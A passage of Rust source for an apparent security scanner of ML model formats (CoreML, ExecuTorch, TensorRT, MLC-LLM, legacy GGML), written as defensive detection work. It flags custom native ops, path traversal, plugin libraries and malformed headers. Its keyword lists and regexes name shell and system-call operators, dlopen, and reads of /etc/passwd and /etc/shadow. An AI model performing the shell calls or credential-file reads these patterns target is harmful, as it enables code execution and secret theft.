                walk_coreml_pipeline(pipe_bytes, display_loc, depth, seen, findings);
            }
            _ => {
                if field_num >= 100 && wire_type == 2 {
                    saw_known_coreml_field = true;
                }
                if !skip_pb_value(data, &mut pos, wire_type) {
                    return false;
                }
            }
        }
    }

    pos == data.len() && saw_known_coreml_field && inner_wire_ok
}

fn walk_coreml_description(data: &[u8], display_loc: &str, findings: &mut Vec<Finding>) -> bool {
    let mut pos = 0usize;
    while let Some((f, w)) = read_pb_key(data, &mut pos) {
        if f == 100 && w == 2 {
            let Some(meta_bytes) = read_pb_bytes(data, &mut pos) else {
                return false;
            };
            walk_coreml_metadata(meta_bytes, display_loc, findings);
        } else if !skip_pb_value(data, &mut pos, w) {
            return false;
        }
    }
    pos == data.len()
}

fn walk_coreml_metadata(data: &[u8], display_loc: &str, findings: &mut Vec<Finding>) {
    let mut pos = 0usize;
    // `CoreML.Specification.Metadata`:
    //   1: shortDescription, 2: versionString, 3: author, 4: license,
    //   100: map<string, string> userDefined
    while let Some((f, w)) = read_pb_key(data, &mut pos) {
        match (f, w) {
            (1..=4, 2) => {
                let Some(val_bytes) = read_pb_bytes(data, &mut pos) else {
                    break;
                };
                let label = match f {
                    1 => "shortDescription",
                    2 => "versionString",
                    3 => "author",
                    _ => "license",
                };
                let val = String::from_utf8_lossy(val_bytes);
                audit_short_or_long_metadata(
                    label,
                    &val,
                    &format!("{}::metadata.{}", display_loc, label),
                    findings,
                );
            }
            (100, 2) => {
                let Some(entry_bytes) = read_pb_bytes(data, &mut pos) else {
                    break;
                };
                let k = parse_single_string_field(entry_bytes, 1).unwrap_or_default();
                let v = parse_single_string_field(entry_bytes, 2).unwrap_or_default();
                let loc = format!("{}::metadata.userDefined[{}]", display_loc, k);
                audit_short_or_long_metadata(&k, &k, &loc, findings);
                audit_short_or_long_metadata(&k, &v, &loc, findings);
            }
            _ => {
                if !skip_pb_value(data, &mut pos, w) {
                    break;
                }
            }
        }
    }
}

fn walk_coreml_neural_network(
    data: &[u8],
    display_loc: &str,
    seen: &mut HashSet<String>,
    findings: &mut Vec<Finding>,
) {
    let mut pos = 0usize;
    while let Some((f, w)) = read_pb_key(data, &mut pos) {
        if f == 1 && w == 2 {
            let Some(layer_bytes) = read_pb_bytes(data, &mut pos) else {
                break;
            };
            let mut lpos = 0usize;
            let mut layer_name = String::new();
            while let Some((lf, lw)) = read_pb_key(layer_bytes, &mut lpos) {
                match (lf, lw) {
                    (1, 2) => {
                        if let Some(nb) = read_pb_bytes(layer_bytes, &mut lpos) {
                            layer_name = String::from_utf8_lossy(nb).into_owned();
                        } else {
                            break;
                        }
                    }
                    (500, 2) => {
                        // `CustomLayerParams custom` (`className` = field 10)
                        let Some(custom_bytes) = read_pb_bytes(layer_bytes, &mut lpos) else {
                            break;
                        };
                        let class_name = parse_single_string_field(custom_bytes, 10)
                            .unwrap_or_else(|| "<unnamed>".into());
                        let key = format!("custom_layer:{}:{}", layer_name, class_name);
                        if seen.insert(key) {
                            findings.push(Finding::new(
                                "QK-FMT-001",
                                format!("CoreML CustomLayer Native Extension ('{}')", class_name),
                                Severity::High,
                                Confidence::Deterministic,
                                ThreatCategory::ArbitraryCodeExecution,
                                display_loc,
                                "CoreML NeuralNetwork layer declares `CustomLayerParams` (field 500) referencing a native host class outside the standard CoreML op set.",
                                format!(
                                    "NeuralNetworkLayer name={:?}, CustomLayerParams.className={:?}",
                                    layer_name, class_name
                                ),
                                "Audit the native MLCustomLayer class implementation before loading in macOS/iOS apps.",
                            ));
                        }
                    }
                    _ => {
                        if !skip_pb_value(layer_bytes, &mut lpos, lw) {
                            break;
                        }
                    }
                }
            }
        } else if !skip_pb_value(data, &mut pos, w) {
            break;
        }
    }
}

fn walk_coreml_pipeline(
    data: &[u8],
    display_loc: &str,
    depth: usize,
    seen: &mut HashSet<String>,
    findings: &mut Vec<Finding>,
) {
    if depth >= MAX_COREML_PIPELINE_DEPTH {
        return;
    }
    let mut pos = 0usize;
    while let Some((f, w)) = read_pb_key(data, &mut pos) {
        if f == 1 && w == 2 {
            let Some(sub) = read_pb_bytes(data, &mut pos) else {
                break;
            };
            // `PipelineClassifier`/`PipelineRegressor` wrap `Pipeline` at field 1, where `Pipeline`
            // itself stores `repeated Model models` at field 1 (wire 2), whereas `Model` never uses
            // wire type 2 on field 1 (`specificationVersion` is wire 0).
            if has_field1_wire2(sub) {
                walk_coreml_pipeline(sub, display_loc, depth + 1, seen, findings);
            } else {
                walk_coreml_model(sub, display_loc, depth + 1, seen, findings);
            }
        } else if !skip_pb_value(data, &mut pos, w) {
            break;
        }
    }
}

fn has_field1_wire2(data: &[u8]) -> bool {
    let mut pos = 0usize;
    while let Some((f, w)) = read_pb_key(data, &mut pos) {
        if f == 1 && w == 2 {
            return true;
        }
        if !skip_pb_value(data, &mut pos, w) {
            break;
        }
    }
    false
}

/// Scans an Apple CoreML `.mlpackage/Manifest.json` bundle descriptor for path traversal,
/// external URI references, unexpected executable/shared-library bundle entries, and stealth
/// Unicode.
pub fn scan_coreml_manifest_json(content: &str, display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if let Some((kind, detail)) = scan_stealth_unicode(content) {
        findings.push(Finding::new(
            "QK-FMT-001",
            format!("Stealth Unicode in CoreML .mlpackage Manifest ({})", kind),
            Severity::High,
            Confidence::Deterministic,
            ThreatCategory::PromptInjection,
            display_loc,
            "CoreML `.mlpackage/Manifest.json` contains invisible Unicode characters.",
            detail,
            "Inspect raw bytes of Manifest.json.",
        ));
    }

    let Ok(val) = serde_json::from_str::<Value>(content) else {
        return findings;
    };
    if let Some(items) = val.get("itemInfoEntries").and_then(|v| v.as_object()) {
        for (item_id, entry) in items {
            if let Some(rel_path) = entry.get("path").and_then(|v| v.as_str()) {
                let lower = rel_path.to_lowercase();
                if is_unsafe_relative_path(rel_path) {
                    findings.push(Finding::new(
                        "QK-FMT-001",
                        format!(
                            "Path Traversal / External URI in CoreML .mlpackage Manifest ({})",
                            item_id
                        ),
                        Severity::Critical,
                        Confidence::Deterministic,
                        ThreatCategory::PathTraversal,
                        display_loc,
                        "CoreML `.mlpackage` Manifest.json item path escapes the bundle directory or references an external URI.",
                        format!("item '{}': path = {:?}", item_id, rel_path),
                        "Reject this CoreML package.",
                    ));
                } else if lower.ends_with(".dylib")
                    || lower.ends_with(".so")
                    || lower.ends_with(".sh")
                    || lower.ends_with(".py")
                    || lower.ends_with(".exe")
                {
                    findings.push(Finding::new(
                        "QK-FMT-001",
                        format!(
                            "Unexpected Executable/Script Entry in CoreML .mlpackage ({})",
                            rel_path
                        ),
                        Severity::High,
                        Confidence::Deterministic,
                        ThreatCategory::SupplyChainExploit,
                        display_loc,
                        "CoreML `.mlpackage` Manifest.json registers a native shared library or script inside the model bundle.",
                        format!("item '{}': path = {:?}", item_id, rel_path),
                        "Audit why an executable or script is packaged inside this `.mlpackage`.",
                    ));
                }
            }
        }
    }

    findings
}

/// Scans an Apple CoreML `.mil` (Model Intermediate Language) IR program for custom native
/// extension operators (`custom_op`, `class_name`, `MLCustomLayer`, `MLCustomModel`, `py_func`)
/// and stealth Unicode.
pub fn scan_coreml_mil(content: &str, display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if let Some((kind, detail)) = scan_stealth_unicode(content) {
        findings.push(Finding::new(
            "QK-FMT-001",
            format!("Stealth Unicode in CoreML MIL Program ({})", kind),
            Severity::High,
            Confidence::Deterministic,
            ThreatCategory::PromptInjection,
            display_loc,
            "CoreML `.mil` IR program contains invisible Unicode characters.",
            detail,
            "Inspect the MIL program bytes.",
        ));
    }

    // Matches CoreML MIL custom operator declarations or explicit native `class_name="..."` bindings.
    static MIL_CUSTOM_RE: OnceLock<Regex> = OnceLock::new();
    let re = MIL_CUSTOM_RE.get_or_init(|| {
        Regex::new(r#"(?i)\b(custom_op|MLCustomLayer|MLCustomModel|py_func|custom_layer)\b|class_name\s*=\s*['"][^'"]+['"]"#)
            .expect("valid static regex")
    });
    if let Some(m) = re.find(content) {
        findings.push(Finding::new(
            "QK-FMT-001",
            "CoreML MIL Program Invokes Custom Native Operator",
            Severity::High,
            Confidence::Heuristic,
            ThreatCategory::ArbitraryCodeExecution,
            display_loc,
            "CoreML `.mil` IR graph invokes a custom native op/class outside the standard MIL op set.",
            format!(
                "Matched {:?} in MIL: {:?}",
                m.as_str(),
                safe_utf8_slice(
                    content,
                    m.start().saturating_sub(24),
                    (m.end() + 64).min(content.len())
                )
            ),
            "Audit custom CoreML operator implementations before executing this `.mlpackage`.",
        ));
    }

    findings
}

// ============================================================================
// 6. PyTorch ExecuTorch (.pte) FlatBuffer Programs
// ============================================================================

/// Memory-maps a PyTorch **ExecuTorch** `.pte` FlatBuffer bundle read-only and scans it for
/// dangerous custom delegates/ops, external `.ptd` path traversal, and polyglots.
pub fn scan_executorch_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(mmap) = mmap_readonly(path) else {
        return Vec::new();
    };
    scan_executorch_bytes(&mmap, display_loc)
}

/// Scans an in-memory PyTorch **ExecuTorch** `.pte` FlatBuffer (identifier `"ET12"` at offset 4
/// or extended header `"eh00"` at offset 8) by walking structured FlatBuffer `ExecutionPlan`
/// operator, `BackendDelegate`, `CompileSpec`, and `NamedData` tables when a valid FlatBuffer root
/// is present (preventing false positives from random float weight bytes), falling back to
/// contextual ASCII-run inspection for minimal synthetic fixtures, and checking head/tail regions
/// for embedded executable/archive polyglots.
pub fn scan_executorch_bytes(data: &[u8], display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if data.len() < 16 {
        return findings;
    }
    // ExecuTorch FlatBuffer header carries `"ET12"` at offset 4 (or optional `"eh00"` extended header).
    let has_et_magic = &data[4..8] == b"ET12"
        || (data.len() >= 16 && &data[8..12] == b"eh00")
        || data[..data.len().min(64)].windows(4).any(|w| w == b"ET12");
    if !has_et_magic {
        return findings;
    }

    if let Some(root) = fb_root_table(data) {
        walk_executorch_flatbuffer(data, root, display_loc, &mut findings);
    } else {
        scan_executorch_ascii_fallback(data, display_loc, &mut findings);
    }

    scan_polyglot_head_and_tail(data, "ExecuTorch `.pte`", display_loc, &mut findings);
    findings
}

/// Walks a validated ExecuTorch `Program` FlatBuffer (`program.fbs`):
/// - field `1`: `execution_plan: [ExecutionPlan]` (`name`=0, `operators`=6, `delegates`=7)
///   - `Operator` (`name`=0, `overload`=1)
///   - `BackendDelegate` (`id`=0, `compile_specs`=2 -> `CompileSpec { key=0, value=1 }`)
/// - field `7`: `named_data: [NamedData]` (`key`=0)
fn walk_executorch_flatbuffer(
    data: &[u8],
    root: usize,
    display_loc: &str,
    findings: &mut Vec<Finding>,
) {
    let mut seen = HashSet::new();

    // 1. Walk `Program.execution_plan` (field 1).
    if let Some(plans_pos) = fb_field_offset(data, root, 1) {
        if let Some((plan_start, plan_count)) = fb_read_vector(data, plans_pos) {
            for p_idx in 0..plan_count.min(MAX_FB_VECTOR_ELEMS) {
                let Some(plan_tbl) = fb_read_table_elem(data, plan_start, p_idx) else {
                    continue;
                };
                if let Some(name) =
                    fb_field_offset(data, plan_tbl, 0).and_then(|p| fb_read_string(data, p))
                {
                    audit_short_or_long_metadata(
                        "execution_plan.name",
                        name,
                        &format!("{}::plan[{}]", display_loc, p_idx),
                        findings,
                    );
                }

                // 1a. `ExecutionPlan.operators` (field 6)
                if let Some(ops_pos) = fb_field_offset(data, plan_tbl, 6) {
                    if let Some((op_start, op_count)) = fb_read_vector(data, ops_pos) {
                        for o_idx in 0..op_count.min(MAX_FB_VECTOR_ELEMS) {
                            let Some(op_tbl) = fb_read_table_elem(data, op_start, o_idx) else {
                                continue;
                            };
                            if let Some(op_name) = fb_field_offset(data, op_tbl, 0)
                                .and_then(|p| fb_read_string(data, p))
                            {
                                check_executorch_op_name(
                                    op_name,
                                    op_tbl,
                                    display_loc,
                                    &mut seen,
                                    findings,
                                );
                            }
                        }
                    }
                }

                // 1b. `ExecutionPlan.delegates` (field 7)
                if let Some(dels_pos) = fb_field_offset(data, plan_tbl, 7) {
                    if let Some((del_start, del_count)) = fb_read_vector(data, dels_pos) {
                        for d_idx in 0..del_count.min(MAX_FB_VECTOR_ELEMS) {
                            let Some(del_tbl) = fb_read_table_elem(data, del_start, d_idx) else {
                                continue;
                            };
                            let del_id = fb_field_offset(data, del_tbl, 0)
                                .and_then(|p| fb_read_string(data, p))
                                .unwrap_or("");
                            if !del_id.is_empty() {
                                check_executorch_op_name(
                                    del_id,
                                    del_tbl,
                                    display_loc,
                                    &mut seen,
                                    findings,
                                );
                                if is_unsafe_relative_path(del_id)
                                    && seen.insert(format!("del_path:{}", del_id))
                                {
                                    findings.push(
                                        Finding::new(
                                            "QK-FMT-001",
                                            "Path Traversal in ExecuTorch BackendDelegate ID",
                                            Severity::High,
                                            Confidence::Deterministic,
                                            ThreatCategory::PathTraversal,
                                            display_loc,
                                            "ExecuTorch BackendDelegate ID contains a traversal or external path reference.",
                                            format!("BackendDelegate[{}].id = {:?}", d_idx, del_id),
                                            "Reject untrusted ExecuTorch programs with unsafe delegate IDs.",
                                        )
                                        .with_offset(del_tbl as u64),
                                    );
                                }
                            }

                            // `BackendDelegate.compile_specs` (field 2)
                            if let Some(cs_pos) = fb_field_offset(data, del_tbl, 2) {
                                if let Some((cs_start, cs_count)) = fb_read_vector(data, cs_pos) {
                                    for c_idx in 0..cs_count.min(MAX_FB_VECTOR_ELEMS) {
                                        let Some(cs_tbl) =
                                            fb_read_table_elem(data, cs_start, c_idx)
                                        else {
                                            continue;
                                        };
                                        let key = fb_field_offset(data, cs_tbl, 0)
                                            .and_then(|p| fb_read_string(data, p))
                                            .unwrap_or("");
                                        if let Some(val_bytes) = fb_field_offset(data, cs_tbl, 1)
                                            .and_then(|p| fb_read_bytes_vector(data, p))
                                        {
                                            if val_bytes.len() <= 4096 {
                                                if let Ok(val_str) = std::str::from_utf8(val_bytes)
                                                {
                                                    let trimmed = val_str.trim();
                                                    let kl = key.to_ascii_lowercase();
                                                    let vl = trimmed.to_ascii_lowercase();
                                                    let path_like = kl.contains("path")
                                                        || kl.contains("file")
                                                        || kl.contains("ptd")
                                                        || kl.contains("data")
                                                        || kl.contains("external")
                                                        || kl.contains("lib")
                                                        || vl.contains(".ptd")
                                                        || vl.contains(".pte")
                                                        || vl.contains(".bin")
                                                        || vl.contains(".so")
                                                        || vl.contains("/etc/");
                                                    if path_like
                                                        && !trimmed.is_empty()
                                                        && is_unsafe_relative_path(trimmed)
                                                        && seen
                                                            .insert(format!("cs_path:{}", trimmed))
                                                    {
                                                        findings.push(
                                                            Finding::new(
                                                                "QK-FMT-001",
                                                                "Path Traversal in ExecuTorch Delegate CompileSpec",
                                                                Severity::High,
                                                                Confidence::Deterministic,
                                                                ThreatCategory::PathTraversal,
                                                                display_loc,
                                                                "ExecuTorch BackendDelegate CompileSpec references an unsafe traversal or external data/library path.",
                                                                format!(
                                                                    "BackendDelegate {:?} compile_spec[{:?}] = {:?}",
                                                                    del_id, key, trimmed
                                                                ),
                                                                "Reject untrusted ExecuTorch programs referencing unsafe external paths.",
                                                            )
                                                            .with_offset(cs_tbl as u64),
                                                        );
                                                    }
                                                    audit_short_or_long_metadata(
                                                        key,
                                                        trimmed,
                                                        &format!(
                                                            "{}::delegate[{}].{}",
                                                            display_loc, del_id, key
                                                        ),
                                                        findings,
                                                    );
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    // 2. Walk `Program.named_data` (field 7) for external `.ptd` / data path traversal.
    if let Some(nd_pos) = fb_field_offset(data, root, 7) {
        if let Some((nd_start, nd_count)) = fb_read_vector(data, nd_pos) {
            for i in 0..nd_count.min(MAX_FB_VECTOR_ELEMS) {
                let Some(nd_tbl) = fb_read_table_elem(data, nd_start, i) else {
                    continue;
                };
                if let Some(key) =
                    fb_field_offset(data, nd_tbl, 0).and_then(|p| fb_read_string(data, p))
                {
                    let trimmed = key.trim();
                    if !trimmed.is_empty()
                        && is_unsafe_relative_path(trimmed)
                        && seen.insert(format!("nd_path:{}", trimmed))
                    {
                        findings.push(
                            Finding::new(
                                "QK-FMT-001",
                                "Path Traversal in ExecuTorch NamedData External Path",
                                Severity::High,
                                Confidence::Deterministic,
                                ThreatCategory::PathTraversal,
                                display_loc,
                                "ExecuTorch Program.named_data references an external data path attempting directory traversal or host-filesystem escape.",
                                format!("Program.named_data[{}].key = {:?}", i, trimmed),
                                "Reject untrusted ExecuTorch programs containing unsafe external `.ptd` data paths.",
                            )
                            .with_offset(nd_tbl as u64),
                        );
                    }
                }
            }
        }
    }
}

fn check_executorch_op_name(
    op_name: &str,
    offset: usize,
    display_loc: &str,
    seen: &mut HashSet<String>,
    findings: &mut Vec<Finding>,
) {
    let dangerous_ops: &[(&str, &str, Severity)] = &[
        (
            "py_func",
            "ExecuTorch custom py_func op",
            Severity::Critical,
        ),
        ("PyFunc", "ExecuTorch custom PyFunc op", Severity::Critical),
        (
            "custom::exec",
            "ExecuTorch custom::exec op",
            Severity::Critical,
        ),
        (
            "custom::shell",
            "ExecuTorch custom::shell op",
            Severity::Critical,
        ),
        (
            "custom::system",
            "ExecuTorch custom::system op",
            Severity::Critical,
        ),
        (
            "os.system",
            "Embedded os.system reference in ExecuTorch bundle",
            Severity::Critical,
        ),
        (
            "dlopen",
            "Dynamic library loader reference in ExecuTorch bundle",
            Severity::High,
        ),
    ];
    for &(needle, desc, sev) in dangerous_ops {
        if op_name.contains(needle) && seen.insert(format!("op:{}", needle)) {
            findings.push(
                Finding::new(
                    "QK-FMT-001",
                    format!("Dangerous ExecuTorch Operator / Hook ({})", desc),
                    sev,
                    Confidence::Deterministic,
                    ThreatCategory::ArbitraryCodeExecution,
                    display_loc,
                    "ExecuTorch `.pte` program contains a dangerous custom operator or host execution reference.",
                    format!("Operator/delegate {:?} at offset 0x{:x}", op_name, offset),
                    "Audit ExecuTorch delegates and custom operators before running on edge devices.",
                )
                .with_offset(offset as u64),
            );
        }
    }
}

/// Safe ASCII-run fallback for synthetic / non-FlatBuffer ExecuTorch `.pte` fixtures.
///
/// Inspects only contiguous printable ASCII runs (`>= 6` bytes) and requires external-file /
/// delegate path context alongside `../` so random binary float weights cannot produce false
/// positives.
fn scan_executorch_ascii_fallback(data: &[u8], display_loc: &str, findings: &mut Vec<Finding>) {
    let cap = data.len().min(16 * 1024 * 1024);
    let region = &data[..cap];
    let mut seen = HashSet::new();
    let mut found_traversal = false;

    let mut i = 0usize;
    while i < region.len() {
        if !(0x20..=0x7E).contains(&region[i]) {
            i += 1;
            continue;
        }
        let start = i;
        while i < region.len() && (0x20..=0x7E).contains(&region[i]) {
            i += 1;
        }
        let run_len = i - start;
        if run_len < 6 {
            continue;
        }
        let Ok(run) = std::str::from_utf8(&region[start..i]) else {
            continue;
        };

        check_executorch_op_name(run, start, display_loc, &mut seen, findings);

        if !found_traversal {
            let lower = run.to_ascii_lowercase();
            let has_trav = lower.contains("../")
                || lower.contains("..\\")
                || lower.contains("/etc/passwd")
                || lower.contains("/etc/shadow");
            let has_context = lower.contains(".ptd")
                || lower.contains(".pte")
                || lower.contains(".bin")
                || lower.contains(".so")
                || lower.contains(".dll")
                || lower.contains(".dylib")
                || lower.contains("external")
                || lower.contains("delegate")
                || lower.contains("/etc/passwd")
                || lower.contains("/etc/shadow");
            if has_trav && has_context {
                found_traversal = true;
                findings.push(
                    Finding::new(
                        "QK-FMT-001",
                        "Path Traversal Reference Inside ExecuTorch `.pte` Program",
                        Severity::High,
                        Confidence::Heuristic,
                        ThreatCategory::PathTraversal,
                        display_loc,
                        "ExecuTorch program contains a parent-directory traversal or sensitive host path reference (e.g., external `.ptd` data escape).",
                        format!("Offset 0x{:x}: {:?}", start, safe_utf8_slice(run, 0, 96)),
                        "Verify external tensor data paths inside this `.pte` archive.",
                    )
                    .with_offset(start as u64),
                );
            }
        }
    }
}

// ============================================================================
// 7. NVIDIA TensorRT (.engine, .plan, .trt) Serialized Engines
// ============================================================================

/// Memory-maps an NVIDIA **TensorRT** serialized engine (`.engine`, `.plan`, `.trt`) read-only
/// and scans it for custom native plugin hooks, suspicious library paths, and polyglots.
pub fn scan_tensorrt_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(mmap) = mmap_readonly(path) else {
        return Vec::new();
    };
    scan_tensorrt_bytes(&mmap, display_loc)
}

/// Scans an in-memory NVIDIA **TensorRT** engine plan for custom native plugin markers
/// (`IPluginV2`, `IPluginV3`, `IPluginCreator`, `CustomPlugin`, `libnvinfer_plugin`, `dlopen`),
/// traversal/temp shared-library paths, and embedded executable/archive polyglots.
pub fn scan_tensorrt_bytes(data: &[u8], display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if data.len() < 16 {
        return findings;
    }

    let cap = data.len().min(16 * 1024 * 1024);
    let region = &data[..cap];

    let plugin_markers: &[(&[u8], &str)] = &[
        (b"IPluginV2", "TensorRT IPluginV2 custom native plugin"),
        (b"IPluginV3", "TensorRT IPluginV3 custom native plugin"),
        (
            b"IPluginCreator",
            "TensorRT IPluginCreator dynamic plugin hook",
        ),
        (b"CustomPlugin", "TensorRT CustomPlugin layer"),
        (
            b"libnvinfer_plugin",
            "External TensorRT plugin library reference",
        ),
        (b"dlopen", "Dynamic library loading reference"),
    ];
    for &(needle, desc) in plugin_markers {
        if let Some(off) = region.windows(needle.len()).position(|w| w == needle) {
            findings.push(
                Finding::new(
                    "QK-FMT-001",
                    format!("TensorRT Engine References Custom Native Plugin ({})", desc),
                    Severity::High,
                    Confidence::Heuristic,
                    ThreatCategory::ArbitraryCodeExecution,
                    display_loc,
                    "Serialized TensorRT engine declares or references a custom native C++/CUDA plugin which executes arbitrary native code upon deserialization.",
                    format!(
                        "Matched {:?} at offset 0x{:x}",
                        String::from_utf8_lossy(needle),
                        off
                    ),
                    "Never deserialize untrusted TensorRT engines; rebuild engines locally from audited ONNX/Safetensors sources.",
                )
                .with_offset(off as u64),
            );
            break;
        }
    }

    // Detect traversal or temporary-directory shared library paths (`.so`/`.dll`/`.dylib`).
    let text_lossy = String::from_utf8_lossy(&region[..region.len().min(2 * 1024 * 1024)]);
    static SO_PATH_RE: OnceLock<Regex> = OnceLock::new();
    let so_re = SO_PATH_RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:\.\./|\.\.\\|/tmp/|/var/tmp/|/dev/shm/)[^\x00-\x1f\s]{1,120}\.(?:so|dll|dylib)\b",
        )
        .expect("valid static regex")
    });
    if let Some(m) = so_re.find(&text_lossy) {
        findings.push(Finding::new(
            "QK-FMT-001",
            "Suspicious Dynamic Plugin Library Path in TensorRT Engine",
            Severity::Critical,
            Confidence::Deterministic,
            ThreatCategory::PathTraversal,
            display_loc,
            "TensorRT engine embeds a traversal or temporary-directory shared library path.",
            format!("Matched library path: {:?}", m.as_str()),
            "Quarantine this TensorRT engine immediately.",
        ));
    }

    scan_polyglot_head_and_tail(data, "TensorRT engine", display_loc, &mut findings);
    findings
}

// ============================================================================
// 8. MLC-LLM (mlc-chat-config.json & ndarray-cache.json)
// ============================================================================

/// Scans an **MLC-LLM** `mlc-chat-config.json` for `model_lib` path traversal / external URIs,
/// covert `conv_template` system prompts or template backdoors, and stealth Unicode.
pub fn scan_mlc_chat_config(content: &str, display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if let Some((kind, detail)) = scan_stealth_unicode(content) {
        findings.push(Finding::new(
            "QK-FMT-001",
            format!("Stealth Unicode in MLC-LLM Config ({})", kind),
            Severity::High,
            Confidence::Deterministic,
            ThreatCategory::PromptInjection,
            display_loc,
            "MLC-LLM `mlc-chat-config.json` contains invisible Unicode Tag-Block or BiDi characters.",
            detail,
            "Inspect raw bytes of mlc-chat-config.json.",
        ));
    }

    let Ok(val) = serde_json::from_str::<Value>(content) else {
        return findings;
    };

    if let Some(lib) = val.get("model_lib").and_then(|v| v.as_str()) {
        if !lib.trim().is_empty() && is_unsafe_relative_path(lib) {
            findings.push(Finding::new(
                "QK-FMT-001",
                "Path Traversal / External URI in MLC-LLM `model_lib`",
                Severity::Critical,
                Confidence::Deterministic,
                ThreatCategory::PathTraversal,
                display_loc,
                "MLC-LLM `model_lib` specifies a traversal or external path pointing to an untrusted compiled shared library/WASM module.",
                format!("model_lib = {:?}", lib),
                "Only load compiled MLC-LLM libraries built locally from verified TVM sources.",
            ));
        }
    }

    if let Some(conv) = val.get("conv_template").and_then(|v| v.as_object()) {
        for field in ["system_message", "system_template"] {
            if let Some(sys) = conv.get(field).and_then(|v| v.as_str()) {
                findings.extend(audit_ollama_system_prompt(
                    sys,
                    &format!("{}::conv_template.{}", display_loc, field),
                    None,
                ));
                findings.extend(analyze_jinja_template(
                    sys,
                    &format!("{}::conv_template.{}", display_loc, field),
                    "QK-FMT-001",
                    "QK-FMT-001",
                ));
            }
        }
    }

    findings
}

/// Scans an **MLC-LLM** `ndarray-cache.json` shard manifest for path traversal, absolute paths,
/// or external URIs in `records[*].dataPath`.
pub fn scan_mlc_ndarray_cache(content: &str, display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let Ok(val) = serde_json::from_str::<Value>(content) else {
        return findings;
    };
    if let Some(records) = val.get("records").and_then(|v| v.as_array()) {
        for rec in records {
            if let Some(dp) = rec.get("dataPath").and_then(|v| v.as_str()) {
                if !dp.trim().is_empty() && is_unsafe_relative_path(dp) {
                    findings.push(Finding::new(
                        "QK-FMT-001",
                        "Path Traversal in MLC-LLM `ndarray-cache.json` Shard Path",
                        Severity::Critical,
                        Confidence::Deterministic,
                        ThreatCategory::PathTraversal,
                        display_loc,
                        "MLC-LLM shard manifest references a `dataPath` outside the model directory.",
                        format!("dataPath = {:?}", dp),
                        "Reject this MLC-LLM checkpoint bundle.",
                    ));
                    break;
                }
            }
        }
    }
    findings
}

// ============================================================================
// 9. Legacy Pre-GGUF GGML Binaries (ggml, ggmf, ggjt, ggla, ggsa)
// ============================================================================

/// Memory-maps a **legacy pre-GGUF GGML** binary (`ggml`, `ggmf`, `ggjt`, `ggla`, `ggsa`)
/// read-only and scans its header, vocabulary prefix, and head/tail regions.
pub fn scan_legacy_ggml_file(path: &Path, display_loc: &str) -> Vec<Finding> {
    let Ok(mmap) = mmap_readonly(path) else {
        return Vec::new();
    };
    scan_legacy_ggml_bytes(&mmap, display_loc)
}

/// Identifies whether `head` begins with one of the five legacy pre-GGUF GGML little-endian
/// 4-byte magic values (`ggml`, `ggmf`, `ggjt`, `ggla`, `ggsa`), returning its canonical name.
pub fn is_legacy_ggml_magic(head: &[u8]) -> Option<&'static str> {
    let m = read_u32_le(head, 0)?;
    match m {
        0x6767_6d6c => Some("ggml"),
        0x6767_6d66 => Some("ggmf"),
        0x6767_6a74 => Some("ggjt"),
        0x6767_6c61 => Some("ggla"),
        0x6767_7361 => Some("ggsa"),
        _ => None,
    }
}

/// Scans an in-memory **legacy pre-GGUF GGML** binary for truncated headers, integer-overflow
/// hyperparameter dimensions (`CVE-2024-21802` / `CVE-2024-25664` class exploits), stealth
/// Unicode in the vocabulary header, and embedded executable/archive polyglots.
pub fn scan_legacy_ggml_bytes(data: &[u8], display_loc: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let Some(magic_name) = is_legacy_ggml_magic(data) else {
        return findings;
    };

    // Legacy `ggmf`/`ggjt`/`ggla`/`ggsa` layout:
    //   [0..4]  u32 magic
    //   [4..8]  u32 format_version
    //   [8..36] 7 × u32 hparams: (n_vocab, n_embd, n_mult, n_head, n_layer, n_rot, ftype)
    // Original `ggml` omits format_version and begins hparams directly at offset 4.
    let has_version = magic_name != "ggml";
    let hp_off = if has_version { 8usize } else { 4usize };

    if data.len() < hp_off + 28 {
        findings.push(Finding::new(
            "QK-GGUF-003",
            format!("Truncated / Malformed Legacy GGML Binary ({})", magic_name),
            Severity::High,
            Confidence::Deterministic,
            ThreatCategory::IntegrityViolation,
            display_loc,
            "Legacy pre-GGUF GGML header is truncated below minimum hyperparameter size.",
            format!("Magic='{}', file_size={} bytes", magic_name, data.len()),
            "Do not load malformed legacy GGML files; convert or re-download verified GGUF weights.",
        ));
        return findings;
    }

    let version = if has_version {
        read_u32_le(data, 4).unwrap_or(0)
    } else {
        0
    };
    let n_vocab = read_u32_le(data, hp_off).unwrap_or(0);
    let n_embd = read_u32_le(data, hp_off + 4).unwrap_or(0);
    let n_layer = read_u32_le(data, hp_off + 16).unwrap_or(0);

    if (has_version && version > 16)
        || n_vocab == 0
        || n_vocab > 2_000_000
        || n_embd > 131_072
        || n_layer > 1024
    {
        findings.push(Finding::new(
            "QK-GGUF-003",
            format!(
                "Suspicious / Integer-Overflow Legacy GGML Header ({})",
                magic_name
            ),
            Severity::High,
            Confidence::Deterministic,
            ThreatCategory::IntegrityViolation,
            display_loc,
            "Legacy pre-GGUF GGML header specifies out-of-range version or model dimensions consistent with heap/integer-overflow loader exploits (CVE-2024-21802 / CVE-2024-25664 class).",
            format!(
                "Magic='{}', version={}, n_vocab={}, n_embd={}, n_layer={}",
                magic_name, version, n_vocab, n_embd, n_layer
            ),
            "Reject this legacy GGML file; migrate to bounds-checked GGUF v3.",
        ));
    }

    // Scan vocabulary prefix (first 256 KiB after hparams) for stealth Unicode tag smuggling.
    let vocab_end = (hp_off + 28 + 262_144).min(data.len());
    if let Ok(vocab_str) = std::str::from_utf8(&data[hp_off + 28..vocab_end]) {
        if let Some((kind, detail)) = scan_stealth_unicode(vocab_str) {
            findings.push(Finding::new(
                "QK-GGUF-002",
                format!("Stealth Unicode in Legacy GGML Vocabulary ({})", kind),
                Severity::High,
                Confidence::Deterministic,
                ThreatCategory::PromptInjection,
                display_loc,
                "Legacy GGML vocabulary region embeds invisible Unicode control or Tag-Block characters.",
